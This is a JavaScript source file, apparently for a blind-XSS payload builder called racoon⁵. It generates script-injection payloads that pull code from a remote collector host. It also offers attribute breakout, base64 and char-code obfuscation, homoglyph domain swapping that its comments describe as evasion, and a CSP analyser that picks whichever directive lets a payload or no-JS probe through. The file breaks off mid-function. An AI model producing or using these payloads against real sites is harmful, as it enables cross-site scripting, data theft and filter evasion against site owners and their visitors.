/* original-style payload builder for racoon⁵.
 * Mode/vector/options UI, CSP-assisted auto-pick, shortboost, and a sandboxed
 * tester that watches probe.php/p.php hits for the current test id. */
(function () {
  'use strict';

  var root = document.getElementById('payload-builder');
  if (!root) return;

  var cfg = window.__RACOON_BUILDER || {};
  var L = cfg.l10n || {};
  var cbBase = cfg.callback || (((cfg.appUrl || location.origin).replace(/^https?:/, '')) + '/p.php?slug=racoon');
  var out = document.getElementById('pb-out');
  var note = document.getElementById('pb-note');
  var statusEl = document.getElementById('pb-status');
  var modesEl = document.getElementById('pb-modes');
  var typesEl = document.getElementById('pb-types');
  var optsEl = document.getElementById('pb-opts');
  var cspEl = document.getElementById('pb-csp');
  var modal = document.getElementById('tester-modal');
  var frame = document.getElementById('tester-frame');
  var tStatus = document.getElementById('tester-status');
  var tLog = document.getElementById('tester-log');
  var tProbes = document.getElementById('tester-probes');
  var testId = '';
  var pollToken = 0;
  var timer = null;
  var loggedIds = {};

  function t(key, fallback) {
    return L[key] || fallback || key;
  }

  function q(base, params) {
    return base + (base.indexOf('?') === -1 ? '?' : '&') + params;
  }

  function identifierBase() {
    var el = document.getElementById('new_identifier');
    if (!el) return '';
    var v = el.value.trim().toLowerCase().replace(/^https?:\/\//, '').replace(/^\/\//, '').replace(/\/+$/, '');
    if (!/^[a-z0-9][a-z0-9.-]*\.[a-z]{2,}(\/[a-z0-9][a-z0-9/_.-]*)?$/.test(v)) return '';
    return '//' + v;
  }

  function attr(value) {
    return '"' + String(value).replace(/"/g, '&quot;') + '"';
  }

  function sep(o) {
    return o.noSpaces ? '/' : ' ';
  }

  function bo(o) {
    return o.breakout ? '">' : '';
  }

  function tail(o) {
    return o.breakout && o.openTag ? '<x="' : '';
  }

  function randomInt(n) {
    return Math.floor(Math.random() * Math.max(1, n));
  }

  function pick(list) {
    return list[randomInt(list.length)];
  }

  // Peta shortboost berasal dari assets/shortboost.js (satu sumber dengan
  // lib/shortboost-data.php; lihat ops/build-shortboost.php).
  var SB_MAP = window.__SHORTBOOST_MAP || {};
  var SB_KEYS = window.__SHORTBOOST_KEYS || Object.keys(SB_MAP).sort(function (a, b) { return b.length - a.length; });

  function shortboostHost(host) {
    SB_KEYS.forEach(function (key) {
      host = host.split(key).join(SB_MAP[key]);
    });
    return host;
  }

  function shortboostUrl(value) {
    // Jangan menulis host lewat setter URL API: setter hostname menjalankan
    // IDNA/UTS46 sehingga homoglyph dinormalisasi kembali ke ASCII sebelum
    // sempat dipakai. Boost string mentah agar karakter homoglyph bertahan.
    var s = String(value || '');
    var m = s.match(/^([a-z][a-z0-9+.-]*:\/\/|\/\/)?([^\/?#]+)([\s\S]*)$/i);
    if (!m) return s;
    return (m[1] || '') + shortboostHost(m[2]) + m[3];
  }

  function canBoostNow() {
    try {
      var h = new URL(cbBase, location.href).hostname;
      if (h && shortboostHost(h) !== h) return true;
    } catch (e) { }
    var ib = identifierBase();
    if (ib) {
      var ih = ib.replace(/^\/\//, '');
      if (shortboostHost(ih) !== ih) return true;
    }
    return false;
  }

  function encJs(js, o) {
    if (o.b64) {
      try { return "eval(atob('" + btoa(js) + "'))"; } catch (e) { }
    }
    if (o.b64 || o.charcode) {
      var codes = [];
      for (var i = 0; i < js.length; i++) codes.push(js.charCodeAt(i));
      return "eval(String.fromCharCode(" + codes.join(",") + "))";
    }
    return js;
  }

  var PB_TYPES = [
    { key: 'script' }, { key: 'image' }, { key: 'svg' }, { key: 'details' },
    { key: 'jquery' }, { key: 'vue' }, { key: 'link' }, { key: 'createel' },
    { key: 'plain' }, { key: 'inline' }, { key: 'tt' }
  ];

  var PB_OPTS = {
    script: ['breakout', 'noSpaces', 'openTag'],
    image: ['breakout', 'noSpaces', 'openTag', 'b64', 'charcode'],
    svg: ['breakout', 'noSpaces', 'openTag', 'b64', 'charcode'],
    details: ['breakout', 'noSpaces', 'openTag', 'b64', 'charcode'],
    jquery: [],
    vue: ['vue2'],
    link: ['b64', 'charcode'],
    createel: ['b64', 'charcode'],
    plain: ['b64', 'charcode'],
    inline: ['breakout', 'noSpaces', 'openTag'],
    tt: []
  };

  var NOJS_TYPES = [
    { key: 'img-src', char: 'i', el: ['img', 'src'] },
    { key: 'style-src', char: 's', el: ['link', 'href'], attrs: ['rel=stylesheet'] },
    { key: 'media-src', char: 'm', el: ['audio', 'src'], attrs: ['preload=auto'] },
    { key: 'font-src', char: 'f', special: 'font' },
    { key: 'frame-src', char: 'r', el: ['iframe', 'src'] },
    { key: 'object-src', char: 'o', el: ['object', 'data'] },
    { key: 'manifest-src', char: 'n', el: ['link', 'href'], attrs: ['rel=manifest'] },
    { key: 'prefetch', char: 'p', el: ['link', 'href'], attrs: ['rel=preload', 'as=image'] },
    { key: 'connect-src', char: 'c', special: 'ping' },
    { key: 'navigation', char: 'v', special: 'meta' },
    { key: 'preload', char: 'l', el: ['link', 'href'], attrs: ['rel=preload', 'as=image'] },
    { key: 'form-action', char: 'k', special: 'form' }
  ];

  var NOJS_BY_KEY = {};
  NOJS_TYPES.forEach(function (item) { NOJS_BY_KEY[item.key] = item; });

  function nojsApplies(key) {
    var item = NOJS_BY_KEY[key];
    if (item && (item.special === 'font' || item.special === 'meta')) return ['breakout', 'openTag'];
    return ['breakout', 'openTag', 'noSpaces'];
  }

  function nojsNote(key) {
    if (key === 'connect-src') return t('note_connect', 'Needs a click.');
    if (key === 'navigation') return t('note_navigation', 'Navigates away.');
    if (key === 'form-action') return t('note_connect', 'Needs a click.');
    return '';
  }

  function builderDomain(o, forceBoost) {
    var ident = identifierBase();
    var d = ident ? ident.slice(2) : String(cbBase || '').replace(/^\/\//, '');
    if ((forceBoost || (o && o.shortboost)) && d) {
      var slash = d.indexOf('/');
      if (slash === -1) d = shortboostHost(d);
      else d = shortboostHost(d.slice(0, slash)) + d.slice(slash);
    }
    return d;
  }

  function buildSnippet(type, o, cb) {
    var d = builderDomain(o);
    var S = '</' + 'script>';
    var bo = o.breakout ? '">' : '';
    var tailPart = (o.breakout && o.openTag) ? '<x="' : '';
    var sep = o.noSpaces ? '/' : ' ';
    var enc = !!(o.b64 || o.charcode);
    var imp = encJs("import('//" + d + "')", o);

    switch (type) {
      case 'script':
        return bo + '<script' + sep + 'src=//' + d + '>' + S + tailPart;
      case 'image':
        return bo + '<img' + sep + 'src=x' + sep + 'onerror=' + imp + '>' + tailPart;
      case 'svg':
        return bo + '<svg' + sep + 'onload=' + imp + '>' + tailPart;
      case 'details':
        return bo + '<details' + sep + 'open' + sep + 'ontoggle=' + imp + '>' + tailPart;
      case 'jquery':
        return '$.getScript("//' + d + '")';
      case 'vue':
        return o.vue2
          ? "{{constructor.constructor('import(\"//" + d + "\")')()}}"
          : "{{_openBlock.constructor('import(\"//" + d + "\")')()}}";
      case 'link':
        return 'javascript:' + imp;
      case 'createel':
        return enc
          ? 'javascript:' + encJs("var a=document.createElement('script');a.src='//" + d + "';document.body.appendChild(a)", o)
          : "javascript:eval('var a=document.createElement(\\'script\\');a.src=\\'//" + d + "\\';document.body.appendChild(a)')";
      case 'plain':
        return encJs("document.head.appendChild(Object.assign(document.createElement('script'),{src:'//" + d + "'}))", o) + ';';
      case 'inline':
        return bo + '<img' + sep + 'src=x' + sep
          + 'onerror="fetch(\'//' + d + '\').then(r=>r.text()).then(t=>document.head.append(Object.assign(document.createElement(\'script\'),{text:t})))">'
          + tailPart;
      case 'tt':
        return "var s=document.createElement('script');s.src=window.trustedTypes?trustedTypes.createPolicy('rac',{createScriptURL:function(u){return u}}).createScriptURL('//" + d + "'):'//" + d + "';document.head.appendChild(s);";
      default:
        return '';
    }
  }

  function buildNojsSnippet(key, o, cb, testId) {
    var item = NOJS_BY_KEY[key] || NOJS_TYPES[0];
    var probe;
    if (identifierBase()) {
      // Probe tanpa JS selalu memakai homoglyph pada domain identifier,
      // mengikuti pola payload_racoon (rac_shortboost_snippet).
      var d = builderDomain(o, true);
      probe = '//' + d + (d.indexOf('/') === -1 ? '/' : '') + '*' + item.char;
    } else {
      // Probe tanpa JS adalah vektor evasion: homoglyph selalu dipakai,
      // sama seperti rac_shortboost_snippet di payload_racoon, walau opsi
      // shortboost sedang mati.
      probe = q(shortboostUrl(cb), 'kind=probe&probe=' + encodeURIComponent(key));
    }
    // test id hanya dipakai sandbox tester untuk mencocokkan hit; tidak
    // pernah muncul di output yang ditampilkan/di-copy pengguna.
    if (testId) probe = q(probe, 'test=' + encodeURIComponent(testId));
    var b = bo(o);
    var tailPart = tail(o);
    var s = sep(o);

    if (item.special === 'font') {
      return b + '<style>@font-face{font-family:ezp;src:url(' + probe + ')}html{font-family:ezp}</style>' + tailPart;
    }
    if (item.special === 'meta') {
      return b + '<meta http-equiv="refresh" content="0;url=' + probe + '">' + tailPart;
    }
    if (item.special === 'ping') {
      return b + '<a href="#" ping=' + attr(probe) + '>link</a>' + tailPart;
    }
    if (item.special === 'form') {
      return b + '<form action=' + attr(probe) + ' method="get"><button type="submit">Send</button></form>' + tailPart;
    }

    var attrs = item.attrs || [];
    var head = [item.el[0]].concat(attrs).join(s);
    return b + '<' + head + s + item.el[1] + '=' + attr(probe) + '>' + tailPart;
  }

  var state = { nojs: false, type: 'script', opts: { breakout: false, openTag: false, noSpaces: false, b64: false, charcode: false, vue2: false, shortboost: !!cfg.shortboost } };

  function setStatus(text, kind) {
    statusEl.textContent = text || '';
    statusEl.className = 'builder-status' + (kind ? ' ' + kind : '');
  }

  function pressMode() {
    Array.prototype.forEach.call(modesEl.querySelectorAll('[data-pb-mode-btn]'), function (btn) {
      var active = btn.getAttribute('data-pb-mode-btn') === (state.nojs ? 'nojs' : 'js');
      btn.setAttribute('aria-pressed', String(active));
    });
  }

  function showTypes() {
    Array.prototype.forEach.call(typesEl.querySelectorAll('[data-pb-type]'), function (btn) {
      var active = btn.getAttribute('data-pb-mode') === (state.nojs ? 'nojs' : 'js')
        && btn.getAttribute('data-pb-type') === state.type;
      btn.setAttribute('aria-pressed', String(active));
      btn.hidden = btn.getAttribute('data-pb-mode') !== (state.nojs ? 'nojs' : 'js');
    });
  }

  function pressType() {
    Array.prototype.forEach.call(typesEl.querySelectorAll('[data-pb-type]'), function (btn) {
      var active = btn.getAttribute('data-pb-mode') === (state.nojs ? 'nojs' : 'js')
        && btn.getAttribute('data-pb-type') === state.type;
      btn.setAttribute('aria-pressed', String(active));
    });
  }

  function applicableOptions() {
    if (state.nojs) return nojsApplies(state.type);
    return PB_OPTS[state.type] || [];
  }

  function syncOpts() {
    var applies = applicableOptions();
    Array.prototype.forEach.call(optsEl.querySelectorAll('[data-pb-opt]'), function (label) {
      var key = label.getAttribute('data-pb-opt');
      if (key === 'shortboost') {
        label.hidden = !canBoostNow();
        return;
      }
      label.hidden = applies.indexOf(key) === -1;
    });
    var openTag = optsEl.querySelector('[data-pb-in="openTag"]');
    if (openTag) {
      openTag.disabled = !state.opts.breakout;
      if (!state.opts.breakout && (openTag.checked || state.opts.openTag)) {
        openTag.checked = false;
        state.opts.openTag = false;
      }
    }
  }

  function recompute() {
    if (!out) return;
    var base = state.opts.shortboost && canBoostNow() ? shortboostUrl(cbBase) : cbBase;
    var value = state.nojs
      ? buildNojsSnippet(state.type, state.opts, base)
      : buildSnippet(state.type, state.opts, base);
    out.value = value;

    var msg = '';
    if (state.nojs) {
      msg = nojsNote(state.type);
    } else if (state.type === 'tt') {
      msg = t('note_tt', '');
    } else if ((state.opts.b64 || state.opts.charcode) && (PB_OPTS[state.type] || []).indexOf('b64') !== -1) {
      msg = t('note_encoding', '');
    } else if (state.type === 'link' || state.type === 'vue' || state.type === 'jquery') {
      msg = t('note_plain', '');
    }
    if (note) note.textContent = msg ? '⚠ ' + msg : '';
  }

  function setMode(nojs, type) {
    state.nojs = !!nojs;
    state.type = type || (state.nojs ? NOJS_TYPES[0].key : 'script');
    pressMode();
    showTypes();
    pressType();
    syncOpts();
    recompute();
  }

  function buildModes() {
    if (!modesEl) return;
    modesEl.innerHTML =
      '<button type="button" class="pbuilder__mode" data-pb-mode-btn="js" aria-pressed="true">' +
        '<span class="pbuilder__mode-t">' + t('mode_js', 'Run JS') + '</span>' +
        '<span class="pbuilder__mode-s">' + t('mode_js_desc', 'Payload as a script; needs script-src.') + '</span>' +
      '</button>' +
      '<button type="button" class="pbuilder__mode" data-pb-mode-btn="nojs" aria-pressed="false">' +
        '<span class="pbuilder__mode-t">' + t('mode_nojs', 'No-JS probe') + '</span>' +
        '<span class="pbuilder__mode-s">' + t('mode_nojs_desc', 'No script; uses an open CSP directive.') + '</span>' +
      '</button>';
  }

  function buildTypes() {
    if (!typesEl) return;
    var js = PB_TYPES.map(function (item) {
      return '<button type="button" data-pb-type="' + item.key + '" data-pb-mode="js" aria-pressed="false">'
        + t('type.' + item.key, item.key) + '</button>';
    }).join('');
    var nojs = NOJS_TYPES.map(function (item) {
      return '<button type="button" data-pb-type="' + item.key + '" data-pb-mode="nojs" hidden aria-pressed="false">'
        + t('nojs.' + item.key, item.key) + '</button>';
    }).join('');
    typesEl.innerHTML = js + nojs;
  }

  function buildOpts() {
    if (!optsEl) return;
    var defs = [
      ['breakout', t('opt.breakout', 'Break out of attribute (">)')],
      ['openTag', t('opt.openTag', 'Append opening tag (<x=)')],
      ['noSpaces', t('opt.noSpaces', 'No spaces (slash separators)')],
      ['vue2', t('opt.vue2', 'Vue 2 / AngularJS')],
      ['b64', t('opt.b64', 'Base64-encode the JS')],
      ['charcode', t('opt.charcode', 'Char-code encode the JS')],
      ['shortboost', t('opt.shortboost', 'shortboost')]
    ];
    optsEl.innerHTML = defs.map(function (def) {
      return '<label class="checkitem" data-pb-opt="' + def[0] + '"><input type="checkbox" data-pb-in="' + def[0] + '"> ' + def[1].replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;') + '</label>';
    }).join('');
  }

  var CSP_DIRECTIVES = ['default-src', 'script-src', 'script-src-elem', 'script-src-attr',
    'style-src', 'style-src-elem', 'style-src-attr', 'img-src', 'font-src', 'connect-src',
    'media-src', 'object-src', 'frame-src', 'child-src', 'worker-src', 'manifest-src',
    'prefetch-src', 'form-action', 'base-uri', 'frame-ancestors', 'navigate-to',
    'report-uri', 'report-to', 'sandbox', 'upgrade-insecure-requests', 'block-all-mixed-content'];

  function collectorHost() {
    try {
      var h = new URL(cbBase, location.href).hostname;
      if (h) return h;
    } catch (e) { }
    var ib = identifierBase();
    if (ib) return ib.replace(/^\/\//, '');
    return location.hostname;
  }

  function analyzeCsp(text, host) {
    host = String(host || '').toLowerCase();
    function splitPolicies(input) {
      var outp = [];
      String(input || '').split(/\r?\n/).forEach(function (line) {
        line = line.trim();
        if (!line) return;
        var reportOnly = false;
        var m = line.match(/^content-security-policy(-report-only)?\s*:\s*/i);
        if (m) {
          reportOnly = !!m[1];
          line = line.slice(m[0].length);
        } else if (/http-equiv/i.test(line) && /content-security-policy/i.test(line)) {
          var content = line.match(/\scontent\s*=\s*(["'])([\s\S]*?)\1/i);
          reportOnly = /content-security-policy-report-only/i.test(line);
          line = content ? content[2] : '';
        } else if (CSP_DIRECTIVES.indexOf((line.split(/\s+/)[0] || '').toLowerCase()) === -1) {
          return;
        }
        line.split(',').forEach(function (chunk) {
          if (chunk.trim()) outp.push({ text: chunk, reportOnly: reportOnly });
        });
      });
      return outp;
    }
    function parseOne(input) {
      var dirs = {};
      String(input || '').split(';').forEach(function (part) {
        var toks = part.replace(/\s+/g, ' ').trim().split(' ');
        var name = (toks.shift() || '').toLowerCase();
        if (name && !Object.prototype.hasOwnProperty.call(dirs, name)) dirs[name] = toks.filter(function (x) { return x !== ''; });
      });
      return dirs;
    }
    function parse(input) {
      return splitPolicies(input).map(function (p) { return { dirs: parseOne(p.text), reportOnly: p.reportOnly }; })
        .filter(function (p) { return Object.keys(p.dirs).length; });
    }
    function chainFor(dir) {
      if (dir === 'script-elem') return ['script-src-elem', 'script-src', 'default-src'];
      if (dir === 'script-attr') return ['script-src-attr', 'script-src', 'default-src'];
      if (dir === 'frame-src') return ['frame-src', 'child-src', 'default-src'];
      if (dir === 'prefetch') return ['prefetch-src', 'default-src'];
      return [dir, 'default-src'];
    }
    function sources(dirs, dir) {
      var chain = chainFor(dir);
      for (var i = 0; i < chain.length; i++) if (dirs[chain[i]]) return dirs[chain[i]];
      return null;
    }
    function lower(list) { return (list || []).map(function (x) { return x.toLowerCase(); }); }
    function has(list, token) { return lower(list).indexOf(token) !== -1; }
    function hasNonceOrHash(list) {
      return lower(list).some(function (x) { return /^'(nonce|sha256|sha384|sha512)-/.test(x); });
    }
    function srcHost(tok) {
      return tok.replace(/^[a-z][a-z0-9+.-]*:\/\//, '').split('/')[0].split(':')[0];
    }
    function hostMatches2(pattern, host) {
      if (pattern === host) return true;
      if (pattern.indexOf('*.') === 0) {
        var base = pattern.slice(2);
        return host === base || host.slice(-(base.length + 1)) === '.' + base;
      }
      return false;
    }
    function allowsHost(list, host) {
      if (list === null) return true;
      var toks = lower(list);
      for (var i = 0; i < toks.length; i++) {
        var tok = toks[i];
        if (tok === "'none'") return false;
        if (tok === '*' || tok === 'https:' || tok === 'http:') return true;
        if (tok.charAt(0) === "'" || tok.charAt(tok.length - 1) === ':') continue;
        if (hostMatches2(srcHost(tok), host)) return true;
      }
      return false;
    }
    function scriptVerdict(dirs, host) {
      if (dirs.sandbox && !has(dirs.sandbox, 'allow-scripts')) {
        return { external: false, inline: false, why: 'sandbox' };
      }
      var elem = sources(dirs, 'script-elem');
      var attr = sources(dirs, 'script-attr');
      var strict = elem !== null && has(elem, "'strict-dynamic'");
      var external, why;
      if (elem === null) {
        external = true;
        why = 'no script-src/default-src';
      } else if (strict) {
        external = false;
        why = 'strict-dynamic';
      } else if (allowsHost(elem, host)) {
        external = true;
        why = 'allowed host';
      } else {
        external = false;
        why = 'host not allowed';
      }
      var inline = attr === null || (has(attr, "'unsafe-inline'") && !hasNonceOrHash(attr) && !has(attr, "'strict-dynamic'"));
      var inlineElem = elem === null || (has(elem, "'unsafe-inline'") && !hasNonceOrHash(elem) && !strict);
      return { external: external, inline: inline && inlineElem, why: why };
    }
    var policies = parse(text);
    if (!policies.length) {
      return { script: 'external', scriptWhy: 'no script-src/default-src', notes: [], open: ['img-src'], best: 'img-src', connectOk: true, imgOk: true };
    }
    var enforced = policies.filter(function (p) { return !p.reportOnly; });
    if (!enforced.length) {
      return { script: 'external', scriptWhy: 'no script-src/default-src', notes: [], open: NOJS_TYPES.map(function (x) { return x.key; }).concat(['navigation']), best: 'img-src', connectOk: true, imgOk: true };
    }
    var external = true, inline = true, okWhy = '', blockWhy = '';
    enforced.forEach(function (p) {
      var v = scriptVerdict(p.dirs, host);
      if (v.external && !okWhy) okWhy = v.why;
      if (!v.external && !blockWhy) blockWhy = v.why;
      external = external && v.external;
      inline = inline && v.inline;
    });
    var res = {
      script: external ? 'external' : (inline ? 'inline' : 'blocked'),
      scriptWhy: external ? okWhy : blockWhy,
      open: [],
      best: '',
      connectOk: enforced.every(function (p) { return allowsHost(sources(p.dirs, 'connect-src'), host); }),
      imgOk: enforced.every(function (p) { return allowsHost(sources(p.dirs, 'img-src'), host); })
    };
    NOJS_TYPES.forEach(function (item) {
      if (enforced.every(function (p) { return allowsHost(sources(p.dirs, item.key), host); })) res.open.push(item.key);
    });
    res.open.push('navigation');
    res.best = res.open[0] || 'img-src';
    res.notes = [];
    if (policies.some(function (p) { return p.reportOnly; })) {
      res.notes.push({ dir: 'report-only', text: t('csp_note_report_only', 'A report-only policy is also present. It only logs.') });
    }
    [['object-src', 'csp_note_object', 'Not restricted. <object> and <embed> load from any host.'],
     ['form-action', 'csp_note_form', 'Not set (no default-src fallback). A form can post to any host.']].forEach(function (pair) {
      var dir = pair[0];
      if (enforced.every(function (p) { return sources(p.dirs, dir) === null; })) {
        res.notes.push({ dir: dir, text: t(pair[1], pair[2]) });
      }
    });
    return res;
  }

  function applyAnalysis(a) {
    if (!a) return;
    if (a.script === 'blocked' && a.best) setMode(true, a.best);
    else setMode(false, 'script');
  }

  function applyCspText(csp) {
    csp = String(csp || '').trim();
    if (!csp) {
      setStatus(t('csp_empty', 'Paste a CSP to pick the right vector.'), 'warn');
      return false;
    }
    var host = collectorHost();
    applyAnalysis(analyzeCsp(csp, host));
    setStatus(t('status_csp', 'CSP analyzed; vector selected automatically.'), 'ok');
    return true;
  }

  function renderCspVerdict(csp) {
    var box = document.getElementById('pb-autopick-verdict');
    if (!box) return;
    var titleEl = document.getElementById('pb-autopick-verdict-title');
    var reasonEl = document.getElementById('pb-autopick-verdict-reason');
    var notesEl = document.getElementById('pb-autopick-notes');
    csp = String(csp || '').trim();
    if (!csp) { box.hidden = true; return; }
    var host = collectorHost();
    var a = analyzeCsp(csp, host);
    var mode = a.script === 'external' ? 'runs' : (a.script === 'inline' ? 'inline' : 'blocked');
    var why = String(a.scriptWhy || '');
    var reasonKey = 'csp_why_not_allowed';
    var reasonFallback = 'script-src does not allow loading from %s.';
    if (why.indexOf('no script-src') !== -1) { reasonKey = 'csp_why_free'; reasonFallback = 'no script-src or default-src, so a script loads freely.'; }
    else if (why === 'allowed host') { reasonKey = 'csp_why_allowed'; reasonFallback = 'script-src allows loading from %s.'; }
    else if (why === 'strict-dynamic') { reasonKey = 'csp_why_strict'; reasonFallback = 'strict-dynamic blocks external script injection.'; }
    else if (why === 'sandbox') { reasonKey = 'csp_why_sandbox'; reasonFallback = 'sandbox without allow-scripts blocks script execution.'; }
    titleEl.className = 'autopick-verdict-title ' + mode;
    titleEl.textContent = t(mode === 'runs' ? 'csp_verdict_runs' : (mode === 'inline' ? 'csp_verdict_inline' : 'csp_verdict_blocked'),
      mode === 'runs' ? 'Script runs' : (mode === 'inline' ? 'Inline script only' : 'Script blocked'));
    reasonEl.textContent = t(reasonKey, reasonFallback).replace('%s', host || 'collector');
    notesEl.innerHTML = '';
    if (mode === 'blocked' && a.best) {
      var bestRow = document.createElement('div');
      bestRow.className = 'autopick-best-row';
      var bestLabel = document.createElement('span');
      bestLabel.className = 'autopick-best-label';
      bestLabel.textContent = t('csp_fallback', 'Fall back to a no-JS probe on an open directive:');
      var chip = document.createElement('button');
      chip.type = 'button';
      chip.className = 'autopick-best-chip';
      chip.textContent = a.best;
      chip.addEventListener('click', function () { applyAutopickFromModal(); });
      bestRow.appendChild(bestLabel);
      bestRow.appendChild(chip);
      notesEl.appendChild(bestRow);
    }
    var rows = [];
    (a.notes || []).forEach(function (n) { rows.push(n); });
    rows.forEach(function (n) {
      var row = document.createElement('div');
      row.className = 'autopick-note';
      var word = document.createElement('span'); word.className = 'autopick-note-word'; word.textContent = t('note_word', 'Note');
      var dir = document.createElement('span'); dir.className = 'autopick-note-dir'; dir.textContent = n.dir;
      var txt = document.createElement('span'); txt.className = 'autopick-note-text'; txt.textContent = n.text;
      row.appendChild(word); row.appendChild(dir); row.appendChild(txt);
      notesEl.appendChild(row);
    });
    box.hidden = false;
  }

  function openAutopick() {
    var modal = document.getElementById('autopick-modal');
    var area = document.getElementById('pb-csp-modal');
    var warn = document.getElementById('pb-autopick-status');
    if (!modal || !area) return;
    if (cspEl && !area.value.trim()) area.value = cspEl.value;
    if (warn) warn.hidden = true;
    modal.hidden = false;
    area.focus();
    renderCspVerdict(area.value);
  }

  function closeAutopick() {
    var modal = document.getElementById('autopick-modal');
    if (modal) modal.hidden = true;
  }

  function autopick() {
    openAutopick();
  }

  function applyAutopickFromModal() {
    var area = document.getElementById('pb-csp-modal');
    var warn = document.getElementById('pb-autopick-status');
    var csp = area ? area.value.trim() : '';
    if (!csp) {
      if (warn) { warn.textContent = t('csp_empty', 'Paste a CSP to pick the right vector.'); warn.hidden = false; }
      if (area) area.focus();
      return false;
    }
    if (cspEl) cspEl.value = csp;
    if (applyCspText(csp)) { closeAutopick(); return true; }
    return false;
  }

  function copyOutput() {
    if (!out) return;
    var text = out.value;
    function done() { setStatus(t('status_copy', 'Output copied.'), 'ok'); }
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(text).then(done).catch(function () {
        out.select();
        document.execCommand && document.execCommand('copy');
        done();
      });
    } else {
      out.select();
      document.execCommand && document.execCommand('copy');
      done();
    }
  }

  function useInForm() {
    if (!out) return;
    var kindKind = document.getElementById('new_kind');
    var kindPayload = document.getElementById('new_payload');
    var custom = document.querySelector('textarea[name="customjs"]');
    var value = out.value.replace(/{{SLUG}}/g, cfg.slug || 'racoon');
    var kind = state.nojs ? 'probe' : state.type;

    if (state.nojs || state.type === 'image' || state.type === 'svg' || state.type === 'details'
        || state.type === 'inline' || state.type === 'link' || state.type === 'script') {
      kindKind.value = state.nojs ? 'probe' : (state.type === 'link' ? 'html' : (state.type === 'script' ? 'html' : state.type));
      kindPayload.value = value;
      if (custom) custom.value = '';
    } else {
      kindKind.value = 'script';
      kindPayload.value = '';
      if (custom) custom.value = value;
    }
    setStatus(t('status_used', 'Output filled the form. Save the payload to use the real slug.'), 'ok');
  }

  function randomId() {
    return Date.now().toString(36) + Math.random().toString(36).slice(2, 10);
  }

  function isHtmlSnippet() {
    return state.nojs || ['script', 'image', 'svg', 'details', 'inline'].indexOf(state.type) !== -1;
  }

  function buildDoc(snippet) {
    var harness = '<script>window.addEventListener("load",function(){setTimeout(function(){window.__racoonTesterRan=true;},250);});</script>';
    if (isHtmlSnippet()) return '<!doctype html><meta charset="utf-8">' + harness + snippet;
    if (state.type === 'link') {
      return '<!doctype html><meta charset="utf-8"><a id="racoon-link" href="' + snippet.replace(/"/g, '&quot;') + '">click</a>'
        + '<script>document.getElementById("racoon-link").click();</script>' + harness;
    }
    return '<!doctype html><meta charset="utf-8"><script>' + snippet + '</script>' + harness;
  }

  function setTestStatus(html) {
    if (tStatus) tStatus.innerHTML = html;
  }

  function statusRows(test, count) {
    return '<div class="row"><span class="k">' + t('test_iframe', 'Iframe') + '</span><span class="v" id="tester-iframe">—</span></div>'
      + '<div class="row"><span class="k">' + t('test_snippet_ran', 'Snippet ran') + '</span><span class="v" id="tester-ran">—</span></div>'
      + '<div class="row"><span class="k">' + t('test_hits', 'Connections') + '</span><span class="v" id="tester-count">' + (count || 0) + '</span></div>'
      + '<div class="row"><span class="k">' + t('test_last', 'Last') + '</span><span class="v" id="tester-last">—</span></div>';
  }

  function refreshTester(data, token) {
    if (!data || token !== pollToken) return;
    var iframe = frame && frame.contentWindow;
    var ran = !!(iframe && iframe.__racoonTesterRan);
    if (!data || !data.count) {
      setTestStatus(statusRows(testId, 0) + '<div class="row"><span class="k">' + t('test_no_hits', 'No connections yet.') + '</span><span class="v">—</span></div>');
    } else {
      setTestStatus(statusRows(testId, data.count));
      var log = tLog || document.getElementById('tester-log');
      if (log) {
        data.reports.forEach(function (r) {
          if (loggedIds[r.id]) return;
          loggedIds[r.id] = true;
          log.textContent += '[' + (r.at || '') + '] ' + (r.kind || r.probe || 'probe') + ' ' + (r.url || '') + '\n';
        });
      }
    }
    var iframeEl = document.getElementById('tester-iframe');
    var ranEl = document.getElementById('tester-ran');
    var countEl = document.getElementById('tester-count');
    var lastEl = document.getElementById('tester-last');
    if (iframeEl) iframeEl.textContent = ran ? 'ready' : 'pending';
    if (ranEl) {
      ranEl.textContent = ran ? t('test_snippet_ran', 'Snippet ran') : t('test_idle', 'Not run');
      ranEl.className = 'v ' + (ran ? 'hit' : 'miss');
    }
    if (countEl) countEl.textContent = String(data.count || 0);
    if (lastEl) lastEl.textContent = data.reports && data.reports.length ? data.reports[data.reports.length - 1].at : '—';
  }

  function pollTester(token) {
    if (token !== pollToken || !testId) return;
    fetch('tester_status.php?test=' + encodeURIComponent(testId) + '&pid=' + encodeURIComponent(cfg.slug || 'racoon'), { cache: 'no-store' })
      .then(function (r) { return r.json(); })
      .then(function (data) { refreshTester(data, token); })
      .catch(function () { });
  }

  function startPolling() {
    if (timer) clearInterval(timer);
    pollToken++;
    var token = pollToken;
    timer = setInterval(function () { pollTester(token); }, 1200);
    pollTester(token);
  }

  function loadSnippet() {
    if (!out || !frame) return;
    testId = randomId();
    loggedIds = {};
    var snippet;
    if (state.nojs) {
      var nojsBase = state.opts.shortboost && canBoostNow() ? shortboostUrl(cbBase) : cbBase;
      snippet = buildNojsSnippet(state.type, state.opts, nojsBase, testId);
    } else {
      snippet = out.value.replace(/{{SLUG}}/g, cfg.slug || 'racoon');
      var baseUsed = '//' + builderDomain(state.opts);
      if (baseUsed) {
        var testSep = baseUsed.indexOf('?') !== -1 ? '&test=' : (/^\/\/[^/]+$/.test(baseUsed) ? '/?test=' : '?test=');
        snippet = snippet.split(baseUsed).join(baseUsed + testSep + testId);
      }
    }
    if (frame) frame.srcdoc = buildDoc(snippet);
    if (tLog) tLog.textContent = '';
    setTestStatus(statusRows(testId));
    setStatus(t('status_test_run', 'Running in sandbox...'), 'warn');
    startPolling();
  }

  function triggerNojsInteraction(doc, key) {
    if (!doc) return;
    try {
      if (key === 'connect-src') {
        var a = doc.querySelector('a[ping]');
        if (a) a.click();
      } else if (key === 'form-action') {
        var f = doc.querySelector('form');
        if (f) { if (f.requestSubmit) f.requestSubmit(); else f.submit(); }
      }
    } catch (e) { }
  }

  function runAllProbes() {
    if (!frame || !frame.contentDocument) return;
    if (!testId) testId = randomId();
    var base = state.opts.shortboost && canBoostNow() ? shortboostUrl(cbBase) : cbBase;
    var doc = frame.contentDocument;
    if (!doc) return;
    NOJS_TYPES.forEach(function (item) {
      var snip = buildNojsSnippet(item.key, state.opts, base, testId)
        .replace(/{{SLUG}}/g, cfg.slug || 'racoon');
      try { doc.body.insertAdjacentHTML('beforeend', snip); } catch (e) { }
    });
    setTimeout(function () {
      triggerNojsInteraction(doc, 'connect-src');
      setTimeout(function () { triggerNojsInteraction(frame.contentDocument, 'form-action'); }, 350);
    }, 350);
